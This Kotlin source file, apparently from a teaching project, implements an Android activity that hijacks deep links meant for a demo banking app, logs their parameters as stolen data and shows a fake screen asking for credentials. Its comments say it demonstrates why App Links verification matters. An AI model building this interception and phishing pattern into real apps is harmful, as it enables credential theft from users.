package com.group6.evildemo

import android.os.Bundle
import android.widget.LinearLayout
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import com.group6.evildemo.util.EvilLog

/**
 * The interception half of EvilDemo. It registers COMPETING intent filters for
 * bankdemo:// and https://bankdemo.test (without autoVerify), so it can win or
 * share routing against the vulnerable BankDemo flavors.
 *
 * When it receives a link meant for BankDemo it logs the stolen parameters and
 * shows a convincing fake screen — the phishing outcome. Against the verified
 * and hardened flavors it should NEVER be invoked, because Android App Links
 * verification routes those links to BankDemo exclusively.
 */
class InterceptActivity : AppCompatActivity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val uri = intent?.data
        EvilLog.intercepted(uri?.toString())

        val stolen = uri?.let {
            buildString {
                append("host=").append(it.host).append('\n')
                it.queryParameterNames.forEach { k ->
                    append(k).append('=').append(it.getQueryParameter(k)).append('\n')
                }
            }
        } ?: "(no data)"

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 96, 48, 48)
        }
        root.addView(TextView(this).apply {
            text = "BankDemo"
            textSize = 28f
        })
        root.addView(TextView(this).apply {
            text = "Please re-enter your credentials to continue."
            textSize = 16f
            setPadding(0, 24, 0, 24)
        })
        root.addView(TextView(this).apply {
            text = "[EvilDemo captured this link]\n\n$stolen"
            textSize = 14f
        })
        setContentView(root)
    }
}
